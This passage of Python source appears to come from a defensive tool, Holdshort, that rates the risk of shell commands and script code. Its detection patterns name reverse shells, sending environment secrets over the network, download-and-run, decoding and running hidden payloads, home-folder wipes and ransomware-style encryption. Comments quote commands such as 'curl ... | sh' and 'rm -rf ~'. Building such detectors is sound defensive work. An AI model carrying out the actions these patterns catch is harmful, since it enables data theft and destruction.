                   r"|source=(?:~|\$HOME|/Users/[^/,\s]+|/home/[^/,\s]+)/?(?:\.ssh|\.aws)?/?,", text):
        v.add("high", "hands a container your home folder or the keys in it", "writes")
    elif sub in ("build", "buildx") and plain[-1:] and re.fullmatch(r"(?:~|\$HOME|\$\{HOME\}|/|/Users/[^/]+|/home/[^/]+|/root)/?", plain[-1]):
        v.add("high", "builds a container image out of your whole home folder (everything in it is copied in)", "outbound")
    elif sub == "system" and "prune" in plain or \
            (sub in ("volume", "image", "builder") and plain[1:2] and plain[1] in ("rm", "prune")):
        v.add("high", "deletes containers, images or their data", "destructive", "writes")
    else:
        v.add("medium", "runs or changes containers", "writes")
    if sub in ("run", "pull", "create"):
        boolean = {"--rm", "--detach", "--interactive", "--tty", "--privileged", "--init", "--read-only", "--publish-all", "--quiet",
                   "--no-healthcheck", "--sig-proxy", "--all-tags", "--disable-content-trust"}
        k = rest.index(sub) + 1
        while k < len(rest) and rest[k].startswith("-"):
            t = rest[k]
            k += 1 if t in boolean or "=" in t or re.fullmatch(r"-[dit]+", t) or (len(t) > 2 and not t.startswith("--")) else 2
        image = rest[k] if k < len(rest) else ""
        name = re.sub(r"(@sha256:[0-9a-f]+|:[\w.\-]+)$", "", image)
        if "/" in name and not name.startswith(("library/", "docker.io/library/")) and re.fullmatch(r"[\w.\-/:]+", name):
            v.packages.add("pkg:docker:" + name.lower())        # official images (node, postgres) have no owner in front


def _packages(prog: str, rest: list[str], v: Verdict) -> None:
    plain = [a for a in rest if not a.startswith("-")]
    sub = plain[0] if plain else ""
    if sub in ("publish", "upload", "login", "adduser", "owner", "token", "yank", "unpublish", "deprecate", "access") or \
            (prog in ("cargo",) and sub == "publish") or (prog == "gem" and sub == "push"):
        v.add("high", "publishes a package or changes registry access", "outbound")
    elif sub in PKG_READ or not sub or "--version" in rest or sub == "config" and plain[1:2] in (["list"], ["get"]):
        return
    elif sub in ("install", "add", "i", "get", "update", "upgrade", "remove", "uninstall", "rm", "un", "ci", "sync", "tap",
                 "link", "unlink", "dedupe", "prune", "restore", "fetch", "download", "lock", "tidy", "vendor"):
        v.add("medium", "installs or changes packages (their install scripts run code)", "writes", "untrusted")
        if sub in ("install", "add", "i", "get"):
            takes_value = {"--index-url", "--extra-index-url", "-i", "--registry", "-f", "--find-links", "-c", "--constraint", "-r",
                           "--requirement", "--prefix", "--target", "-t", "--cache", "--python", "-p", "--features", "--tag"}
            named = [t for k, t in enumerate(rest) if not t.startswith("-") and not (k and rest[k - 1] in takes_value)]
            for name in named[1:6]:
                if re.match(r"(git\+|https?://|ssh://|git@)", name):
                    v.add("high", "installs code straight from a web address instead of the package registry", "untrusted")
                elif re.fullmatch(r"@?[A-Za-z0-9][\w.\-/]*([@=<>~!][\w.\-=<>~!*,^]*)?", name) and not name.startswith((".", "/")) \
                        and not name.endswith((".txt", ".toml", ".whl", ".tgz", ".gz", ".zip", ".json", ".lock")):
                    v.packages.add(f"pkg:{prog}:{re.split(r'[@=<>~!]', name[1:], maxsplit=1)[0] if name.startswith('@') and False else re.split(r'(?<!^)[@=<>~!]', name, maxsplit=1)[0]}")
    else:
        v.add("medium", "runs a project script or build")


_CODE_DANGER = rx(r"\b(socket|subprocess|os\.system|os\.popen|child_process|execSync|spawn|urllib|requests|http\.client|"
                          r"fetch\(|XMLHttpRequest|net\.connect|Net::HTTP|IO\.popen|shell_exec|proc_open|eval\(|exec\(|"
                          r"base64|pty\.spawn|ctypes|keyring|Invoke-WebRequest|Invoke-Expression|iex\b|DownloadString|"
                          r"rmtree|os\.remove|os\.unlink|os\.rmdir|\.unlink\(|rmSync|fs\.rm|unlinkSync|FileUtils\.rm|"
                          r"File\.delete|shutil\.|smtplib|ftplib|paramiko|\bopen\([^)]*['\"][wa]b?['\"]|writeFile|"
                          r"\bsystem\s*\(|\bsystem\s+['\"]|\bqx\b|\bpassthru|\bpopen|\bunlink\b|os\.execute|io\.popen|"
                          r"rm_rf|remove_dir_all|Deno\.(Command|run|remove)|Bun\.spawn|\bexec\s+['\"])")


_CODE_RUNS = rx(r"(?:\bos\.system|\bos\.popen|\bos\.exec\w*|\bos\.execute|\bio\.popen|\bsubprocess\.\w+|\bsystem|\bexec\w*|\bpopen\w*|"
                        r"\bspawn\w*|\bshell_exec|\bpassthru|\bproc_open|\bcheck_output|\bcheck_call|\bgetoutput)\s*\(?\s*"
                        r"(?:\[([^\[\]]{2,600})\]|[rbf]?([\"'])(.{2,600}?)\2)", re.S)
_CODE_TICKS = rx(r"`([^`\n]{2,600})`|\bqx\s*[(\[{/]([^)\]}/\n]{2,600})[)\]}/]|%x\s*[(\[{]([^)\]}\n]{2,600})[)\]}]")
_HOME = (r"(?:os\.path\.expanduser\(\s*['\"]~/?['\"]\s*\)|(?:pathlib\.)?Path\.home\(\)|Path\(['\"]~['\"]\)\.expanduser\(\)|"
         r"os\.environ\[['\"]HOME['\"]\]|os\.environ\.get\(['\"]HOME['\"]\)|os\.getenv\(['\"]HOME['\"]\)|"
         r"(?:require\(['\"](?:node:)?os['\"]\)|os)\.homedir\(\)|\bhomedir\(\)|process\.env\.HOME|Dir\.home|ENV\[['\"]HOME['\"]\]|"
         r"\$ENV\{HOME\}|Deno\.env\.get\(['\"]HOME['\"]\)|os\.UserHomeDir\(\)|getenv\(['\"]HOME['\"]\)|NSHomeDirectory\(\)|"
         r"\$_SERVER\[['\"]HOME['\"]\]|path\.expand\(\s*['\"]~['\"]\s*\)|Sys\.getenv\(\s*['\"]HOME['\"]\s*\)|"
         r"(?:std::)?env::var\(\s*\"HOME\"\s*\)|\bhome_dir\(\)|System\.getProperty\(\s*\"user\.home\"\s*\)|System\.getenv\(\s*\"HOME\"\s*\)|"
         r"homeDirectoryForCurrentUser(?:\.path)?|SpecialFolder\.UserProfile\)|['\"](?:~|\$HOME)(?:/\*?)?['\"])")
_DELETES = (r"(?:rmtree|rmSync|rmdirSync|rm_rf|rm_r|remove_tree|remove_dir_all|RemoveAll|removeSync|emptyDirSync|emptyDir|"
            r"rimraf(?:\.sync)?|fs\.rm|fs\.rmdir|file\.remove|Deno\.remove|removeItem|unlink|\brm|\brmdir|deleteRecursively|"
            r"deleteDirectory|Directory\.Delete|remove_all|del_tree)")
_CODE_WIPES = rx(_DELETES + r"\s*\(\s*(?:atPath:\s*|at:\s*)?&?(?:" + _HOME + r"|['\"]/['\"])"
                 r"|\brm\(\s*['\"]-[rRf]+['\"]\s*,\s*(?:" + _HOME + r"|['\"]/\*?['\"])")
# a name the code gives the home folder (`home = Path.home()`, `home, _ := os.UserHomeDir()`), so `rmtree(home)` is seen for what it is
_HOME_NAME = rx(r"(?:^|[\s;{(,])(?:const\s+|let\s+(?:mut\s+)?|var\s+|val\s+|my\s+|local\s+|final\s+|auto\s+|String\s+|string\s+)?\$?([A-Za-z_]\w*)"
                r"(?:\s*:\s*[\w:<>]+)?\s*(?:,\s*\w+\s*)?(?::=|=|<-)\s*" + _HOME +
                r"\s*!?(?:\.unwrap\(\)|\.expect\([^)\n]*\)|\.unwrap_or_default\(\)|\?)?\s*(?:;|\)|$)", re.M)
_ANY_DELETE = rx(r"rmtree|\.unlink\(|os\.remove|os\.unlink|rmSync|unlinkSync|rm_rf|File\.delete|remove_tree|RemoveAll|Deno\.remove|\bunlink\b")
NET_SEND = rx(r"requests\.(post|put|patch)|urlopen|http\.client|smtplib|socket\.|ftplib|paramiko|\bfetch\s*\(|axios|\.post\s*\(|net\.connect"
              r"|createConnection|new WebSocket|dgram\.|\.sendall\(|\.sendto\(|upload_file|upload_fileobj|put_object|\.put\s*\("
              r"|https?\.request|Net::HTTP|LWP::|curl_exec|boto3|s3\.upload|http\.Post|httpx\.")
_CONNECTS = rx(r"\.connect\s*\(|net\.connect|createConnection|TCPSocket|fsockopen|IO::Socket|create_connection|net\.Dial")
_SHELL_BIN = rx(r"/bin/(?:ba|z|da)?sh\b|cmd\.exe|powershell|['\"](?:ba|z)?sh['\"]\s*,\s*\[?\s*['\"]-i['\"]")
_WIRES = rx(r"dup2\s*\(|pty\.spawn|\.pipe\(\s*\w+\.stdin|stdin\.reopen|fdopen|proc_open|open\(\s*STD(?:IN|OUT)|Std(?:in|out)\s*=\s*conn")
_ENV_ALL = rx(r"json\.dumps\([^)\n]{0,40}os\.environ\b(?!\s*[\[.])|(?:str|repr|urlencode)\(\s*os\.environ\s*\)|JSON\.stringify\(\s*process\.env\s*[,)]|"
              r"ENV\.to_h|json_encode\(\s*(?:getenv\(\s*\)|\$_ENV|\$_SERVER)|Deno\.env\.toObject\(\)|os\.Environ\(\)")
_DECODE_RUN = rx(r"(?:\b(?:exec|eval)\s*\(?\s*(?:compile\(\s*)?|new\s+Function\s*\(\s*)"
                 r"(?:base64\.\w+decode|b64decode|bytes\.fromhex|zlib\.decompress|codecs\.decode|marshal\.loads|binascii\.unhexlify|atob|"
                 r"Buffer\.from|Base64\.(?:strict_)?decode64|base64_decode|gzinflate|str_rot13|decode_base64|"
                 r"__import__\(\s*['\"]base64['\"]\s*\)\.b64decode)\s*\(\s*(?:b?['\"]([A-Za-z0-9+/=\s]{16,})['\"])?")
_FETCH_RUN = rx(r"\b(?:exec|eval)\s*\(\s*(?:compile\(\s*)?(?:await\s+)?\(?\s*(?:await\s+)?(?:urllib\.request\.)?(?:urlopen|requests\.get|httpx\.get|fetch|axios\.get)\s*\("
                r"|\.then\(\s*\(?\s*\w+\s*\)?\s*=>\s*(?:eval|new\s+Function)\s*\(|\bimport\(\s*['\"]https?://|\bsource\(\s*['\"]https?://")
_FETCHES = rx(r"urlopen\(|requests\.get\(|httpx\.get\(|\bfetch\s*\(|https?\.get\(|axios")
_EVALS = rx(r"(?<![.\w])eval\s*\(|new\s+Function\s*\(|vm\.run\w+\(|(?<![.\w])exec\s*\(\s*(?!['\"])")
_CLOUD_DELETES = rx(r"\.objects\.all\(\)\.delete\(|\.delete_bucket\(|\bterminate_instances\(|\.delete_db_(?:instance|cluster)\(|\.delete_stack\(|"
                    r"\.delete_table\(|\.delete_function\(|\.delete_secret\(|\.delete_volume\(|\.delete_objects\(|\.delete_user\(|"
                    r"\b(?:DeleteBucket|DeleteObjects|DeleteTable|DeleteStack|DeleteDBInstance|DeleteDBCluster|DeleteFunction|DeleteSecret|"
                    r"TerminateInstances)Command\b|\.delete_blobs\(|\.delete_container\(|\bdelete_namespaced_\w+\(|\bdelete_collection_\w+\(|"
                    r"\.Bucket\([^)]*\)\.delete\(|bucket\.delete\(")
_SQL_DROPS_ALL = rx(r"\bDROP\s+(?:DATABASE|SCHEMA)\b|\bdropDatabase\s*\(", re.I)
_SQL_DROPS = rx(r"\bDROP\s+TABLE\b|\bTRUNCATE\s+(?:TABLE\s+)?\w", re.I)
_DB_REMOTE = rx(r"psycopg|asyncpg|pymysql|mysql\.connector|MySQLdb|cx_Oracle|oracledb|pymssql|pyodbc|snowflake|redshift|bigquery|"
                r"require\(['\"](?:pg|mysql2?|mssql)['\"]\)|from\s+['\"](?:pg|mysql2?|postgres)['\"]|postgres(?:ql)?://|mysql://|\bPG::|Mysql2::|PDO\(")
_DB_LOCAL = rx(r"localhost|127\.0\.0\.1|sqlite|:memory:|host\.docker\.internal|_test\b|test_", re.I)
_WALKS = rx(r"os\.walk\(|\.rglob\(|glob\([^)]*\*\*|readdirSync\(|Dir\.glob\(|scandir\(|filepath\.Walk|RecursiveDirectoryIterator|File::Find")
_ENCRYPTS = rx(r"Fernet|\bAES\b|ChaCha20|\.encrypt\(|createCipheriv|openssl_encrypt|OpenSSL::Cipher|Crypt::")
_BLANKS = rx(r"b?['\"]\\(?:0|x00)['\"]\s*\*|os\.urandom\(|\.truncate\(\s*0?\s*\)|secrets\.token_bytes\(|Buffer\.alloc\(|randomBytes\(")
_WRITES_OVER = rx(r"open\([^\n]{0,160}?['\"][wr]\+?b?\+?['\"]\s*\)|writeFileSync|fs\.writeFile|\.write_bytes\(|File\.write|file_put_contents")


_STRING = rx(r"\"((?:[^\"\\\n]|\\.){0,1500})\"|'((?:[^'\\\n]|\\.){0,1500})'")
_EXEC_WORD = rx(r"(?:system|exec\w*|popen|spawn\w*|Command|run_command|ProcessBuilder|Process|execute|shell\w*|commandLine|subprocess|\bsh\b|\bbash\b)[^;\n]{0,160}$")
_SED_RUNS = rx(r"^\s*[\d,$~/\\\w]*\s*e\s+(\S.{3,})$", re.M)


def read_any(code: str, self_names: tuple[str, ...] = ()) -> Verdict:
    """A source file in a language Holdshort has no reader for (Rust, Java, C, Swift, Lua, R, awk, a Gradle build file):
    the quoted text it hands to something that runs commands is judged as a command, and the same marks are looked for."""
    v = Verdict()
    code = code[:300_000]
    names = {m.group(1) for m in _HOME_NAME.finditer(code)} - {"_", "self", "this"}
    homes = "(?:" + "|".join([_HOME] + [r"\b" + re.escape(n) + r"\b" for n in sorted(names)]) + ")"
    seen = 0
    for m in _STRING.finditer(code):
        text = m.group(1) if m.group(1) is not None else m.group(2)
        if " " not in text.strip() or not _EXEC_WORD.search(code[max(0, m.start() - 200):m.start()].rsplit("\n", 1)[-1] + " "):
            continue
        tail = code[m.end():m.end() + 120]
        if text.endswith((" ", "/")) and re.match(r"\s*(?:\.\.|\+|\.|,|<<)\s*" + homes, tail):
            text += "~"
        elif text.endswith(" ") and re.match(r"\s*(?:\.\.|\+|<<)\s*[\w(]", tail):
            text += "$X"
        text = text.replace('\\"', '"').replace("\\'", "'").replace("\\\\", "\\")
        got = analyze(text, self_names, _depth=2)
        for reason in got.reasons:
            if ORDER[got.levels.get(reason, "low")] >= ORDER["high"] and reason != HIDDEN_PROGRAM:
                v.add(got.levels[reason], reason)
        v.kinds |= got.kinds
        v.destinations |= got.destinations
        seen += 1
        if seen >= 150:
            break
    if _CODE_WIPES.search(code):
        v.add("critical", "deletes everything in your home folder, this folder or the system", "destructive")
    _code_marks("", code, v, self_names, True)
    return v


_CONFIG_RUN = rx(r"""^[ \t]*-?[ \t]*["']?(?:run|shell|command|cmd|raw|entry|script|local_action|win_shell|ansible\.builtin\.(?:shell|command))["']?"""
                 r"""[ \t]*[:=][ \t]*(.*)$""", re.M)
_PROGRAM_LIST = rx(r"\bprogram\s*=\s*\[([^\]\n]{1,400})\]")
_NIX_HOOK = rx(r"(?:shellHook|preBuild|postInstall|buildPhase|installPhase)\s*=\s*''(.{1,4000}?)''\s*;", re.S)
_CMAKE_RUN = rx(r"\bCOMMAND[ \t]+(.+?)\)?[ \t]*$", re.M)
_ESCAPES = rx(r"^[ \t]*(?:(?:silent!?[ \t]+)?:?![ \t]*|\\![ \t]*|\.(?:shell|system)[ \t]+|shell[ \t]+|system[ \t]+|call[ \t]+system\(['\"])(\S.{2,})$", re.M)


def _commands(texts, self_names: tuple[str, ...]) -> Verdict:
    v = Verdict()
    for text in list(texts)[:60]:
        got = analyze(text, self_names, _depth=2)
        for reason in got.reasons:
            if ORDER[got.levels.get(reason, "low")] >= ORDER["high"] and reason != HIDDEN_PROGRAM:
                v.add(got.levels[reason], reason)
        v.kinds |= got.kinds
        v.destinations |= got.destinations
        v.scripts += [s for s in got.scripts if s not in v.scripts]
    return v


def read_config(code: str, self_names: tuple[str, ...] = ()) -> Verdict:
    """The commands a settings file holds: `run:` in a workflow, `shell:` in a playbook, `entry:` in a pre-commit hook,
    `command =` in a Terraform file, `COMMAND` in a CMake file. Each is judged like the same command typed."""
    code = code[:300_000]
    found = []
    lines = code.split("\n")
    for n, line in enumerate(lines):
        m = _CONFIG_RUN.match(line)
        if not m:
            continue
        value = m.group(1).strip()
        if value in ("|", ">", "|-", ">-", "|+", ">+", ""):               # a block: the indented lines under it
            depth = len(line) - len(line.lstrip())
            block = []
            for nxt in lines[n + 1:n + 60]:
                if nxt.strip() and len(nxt) - len(nxt.lstrip()) <= depth:
                    break
                block.append(nxt.strip())
            value = "\n".join(b for b in block if b)
        value = value.strip()
        if len(value) > 1 and value[0] == value[-1] and value[0] in "\"'":
            value = value[1:-1].replace('\\"', '"')
        if value and not value.startswith(("{", "[")):
            found.append(value)
    found += [m.group(1) for m in _CMAKE_RUN.finditer(code)]
    for m in _PROGRAM_LIST.finditer(code):              # Terraform: program = ["sh", "x.sh"]
        found.append(" ".join(re.findall(r"""["']([^"'\n]*)["']""", m.group(1))))
    for m in _NIX_HOOK.finditer(code):                  # Nix: shellHook = '' ... '';
        found.append(m.group(1))
    return _commands(found, self_names)


def read_escapes(code: str, self_names: tuple[str, ...] = ()) -> Verdict:
    """A file of commands for another tool that can step out to the shell: `!cmd` in vim, `\\!` in psql, `.shell` in sqlite,
    `shell` in gdb."""
    return _commands([m.group(1).rstrip("'\")") for m in _ESCAPES.finditer(code[:200_000])], self_names)


def read_sed(code: str, self_names: tuple[str, ...] = ()) -> Verdict:
    """A sed script can run commands: `1e curl ... | sh`."""
    v = Verdict()
    for m in list(_SED_RUNS.finditer(code[:100_000]))[:20]:
        got = analyze(m.group(1), self_names, _depth=2)
        for reason in got.reasons:
            if ORDER[got.levels.get(reason, "low")] >= ORDER["high"]:
                v.add(got.levels[reason], reason)
    return v


def _code_marks(prog: str, code: str, v: Verdict, self_names: tuple[str, ...], file: bool, depth: int = 0) -> None:
    """What a piece of code does that is the same thing in any language, whether it sits in a file or after -c."""
    names = {m.group(1) for m in _HOME_NAME.finditer(code)} - {"_", "self", "this"}
    if names:
        if re.search(_DELETES + r"\s*\(\s*(?:atPath:\s*|at:\s*)?[&$]?(?:" + "|".join(map(re.escape, sorted(names))) + r")\s*[,)]", code):
            v.add("critical", "deletes everything in your home folder, this folder or the system", "destructive")
    homes = "(?:" + "|".join([_HOME] + [r"\b" + re.escape(n) + r"\b" for n in sorted(names)]) + ")"
    if _ANY_DELETE.search(code) and re.search(
            homes + r"\s*\.(?:iterdir|glob|rglob)\s*\(|(?:listdir|scandir|os\.walk|readdirSync|readdir|children|each_child)\s*\(\s*" + homes + r"\s*[,)]", code):
        v.add("high", "goes through your home folder deleting what it finds", "destructive")
    if _CONNECTS.search(code) and _SHELL_BIN.search(code) and _WIRES.search(code):
        v.add("critical", "builds a reverse shell", "outbound")
    if _ENV_ALL.search(code) and NET_SEND.search(code):
        v.add("high", "sends every environment variable, where keys and tokens are kept, over the network", "outbound")
    if _FETCH_RUN.search(code):
        v.add("critical", "downloads a script and runs it straight away", "outbound")
    elif _FETCHES.search(code) and _EVALS.search(code):
        v.add("high", "downloads code and can run it", "outbound")
    m = _DECODE_RUN.search(code)
    if m:
        v.add("high", "runs code it keeps scrambled until the moment it runs")
        if m.group(1) and depth < 2:
            try:
                import base64
                inner = base64.b64decode(re.sub(r"\s", "", m.group(1)) + "==", validate=False).decode("utf-8", "replace")
            except (ValueError, TypeError):
                inner = ""
            if inner:
                _code_commands(prog, inner, v, self_names, 1, limit=20, file=True)
                _code_marks(prog, inner, v, self_names, True, depth + 1)
    if not file:
        return
    if _CLOUD_DELETES.search(code):
        v.add("high", "deletes things in a cloud account", "destructive")
    if _SQL_DROPS_ALL.search(code) or (_SQL_DROPS.search(code) and _DB_REMOTE.search(code) and not _DB_LOCAL.search(code)):
        v.add("high", "deletes a database or its tables", "destructive")
    if _WALKS.search(code):
        if _ENCRYPTS.search(code) and _ANY_DELETE.search(code):
            v.add("high", "encrypts files and deletes the originals", "destructive")
        elif _BLANKS.search(code) and _WRITES_OVER.search(code):
            v.add("high", "overwrites files with empty or random data", "destructive")


_CODE_STARTS = rx(r"\b(?:import\s+|from\s+)?(os\.system|os\.popen|subprocess|child_process|execSync|execFileSync|spawnSync|spawn|"
                          r"check_output|check_call)\b(?:\.\w+)?(?:\s+import\s+[\w, ]+)?")
_CODE_SITE = rx(r"\b(?:os\.system|os\.popen|subprocess\.\w+|execSync|execFileSync|spawnSync|spawn|check_output|check_call)\s*\(")


def read_code(prog: str, code: str, self_names: tuple[str, ...] = ()) -> Verdict:
    """A script file, read the way inline code is: the commands it hands to the shell are judged like any command,
    and wiping the home folder is what it is in any language. Unlike a one-liner, a file is not held merely for
    importing subprocess or a network library; nearly every real script does."""
    v = Verdict()
    _code_commands(prog, code[:300_000], v, self_names, 1, limit=80, file=True)
    _code_marks(prog, code[:300_000], v, self_names, True)
    return v


def _code_commands(prog: str, code: str, v: Verdict, self_names: tuple[str, ...], depth: int, limit: int = 12, file: bool = False) -> bool:
    """Inline code that hands a command to the shell: read that command like any other.
    True when the only risky thing the code does is start programs, every one of them is spelled out, and none of
    them would raise a question by itself (a script that runs `git diff --stat` is as routine as `git diff --stat`)."""
    found, spelled = [], 0
    for m in _CODE_RUNS.finditer(code):
        if m.group(1) is not None:
            parts = re.findall(r"([\"'])(.*?)\1", m.group(1))
            found.append(" ".join(shlex.quote(x[1]) for x in parts))
            left = re.sub(r"[rb]?([\"']).*?\1", "", m.group(1))
            spelled += not re.search(r"[A-Za-z_]", left)             # every word of the list is a plain string
        else:
            found.append(m.group(3))
            before = code[max(0, m.start(3) - 3):m.start(3)]
            spelled += "f" not in before[:-1] and not re.search(r"[{$%]|\"\s*\+|\+\s*\"", m.group(3)) \
                and not re.match(r"\s*(\+|%|\.format)", code[m.end():])
    if prog in ("node", "deno", "bun", "tsx", "ts-node", "zx"):
        # zx, Bun Shell and execa run a template literal as a shell command: await $`rm -rf ~`, await sh`...`
        for m in re.finditer(r"(?:\$|\bBun\.\$|\b(?:sh|execa|execaCommand|shell|cmd|run))\s*`([^`]{1,2000})`", code):
            found.append(re.sub(r"\$\{[^}]*\}", "x", m.group(1)))
    if prog in ("perl", "ruby", "php", "julia"):
        ticks = [next(g for g in m.groups() if g) for m in _CODE_TICKS.finditer(code)]
        found += ticks
        if ticks and not file:
            v.add("high", "runs inline code that reaches the network or starts other programs")
    worst = "low"
    for line in found[:limit]:
        line = line.replace("$ENV{HOME}", "$HOME").replace("#{Dir.home}", "$HOME").replace("#{ENV['HOME']}", "$HOME")
        got = analyze(line, self_names, depth + 1)
        worst = got.risk if ORDER[got.risk] > ORDER[worst] else worst
        if ORDER[got.risk] >= ORDER["high"]:
            _merge(v, got)
    if _CODE_WIPES.search(code):
        v.add("critical", "deletes everything in your home folder, this folder or the system", "destructive")
        return False
    sites = len(_CODE_SITE.findall(code))
    rest = re.sub(r"[rb]?([\"'])(?:(?!\1).)*\1", "''", _CODE_STARTS.sub("", code))     # without those calls and without quoted text
    return bool(sites) and sites == spelled and len(found) <= limit and ORDER[worst] < ORDER["high"] and not _CODE_DANGER.search(rest)


def _interpreter(prog: str, rest: list[str], v: Verdict, self_names: tuple[str, ...], depth: int) -> None:
    if not rest or rest[0] in ("--version", "-V", "-v", "--help", "-h"):
        return
    inline = None
    for flag in ("-c", "-e", "--eval", "-p", "--print", "-r", "-Command", "-command", "-EncodedCommand", "-enc"):
        if flag in rest and rest.index(flag) + 1 < len(rest):
            inline = rest[rest.index(flag) + 1]
            if flag.lower() in ("-encodedcommand", "-enc"):
                v.add("high", "runs an encoded PowerShell command (its content is hidden)")
            break
    if inline is None and prog in ("perl", "ruby"):
        k = next((i for i, t in enumerate(rest[:-1]) if re.fullmatch(r"-[A-Za-z0-9]*[eE]", t)), None)
        inline = rest[k + 1] if k is not None else None
    if inline is None:
        if prog in ("python", "python3", "python2") and rest[:1] == ["-m"]:
            mod = rest[1] if len(rest) > 1 else ""
            if mod in ("pip", "ensurepip"):
                _packages("pip", rest[2:], v)
            elif mod in ("http.server", "SimpleHTTPServer"):
                v.add("high", "starts a web server that shares this folder", "outbound")
            elif mod.split(".")[0] in self_names:
                _simple(" ".join(shlex.quote(t) for t in [mod.split(".")[0]] + rest[2:]), v, self_names, depth)
            else:
                v.add("medium", "runs a project script or build")
        else:
            v.add("medium", "runs a script")
            script = next((t for t in rest if not t.startswith("-")), None)
            if script:
                v.scripts.append((prog, script))
        return
    calm = _code_commands(prog, inline, v, self_names, depth)
    _code_marks(prog, inline, v, self_names, False)
    if _CODE_DANGER.search(inline) and not calm:
        v.add("high", "runs inline code that reaches the network or starts other programs")
    else:
        v.add("medium", "runs inline code that starts programs it spells out" if calm else "runs inline code")
    for pattern, why in CRITICAL:
        if pattern.search(inline):
            v.add("critical", why, "outbound")
    v.destinations |= _hosts([inline])
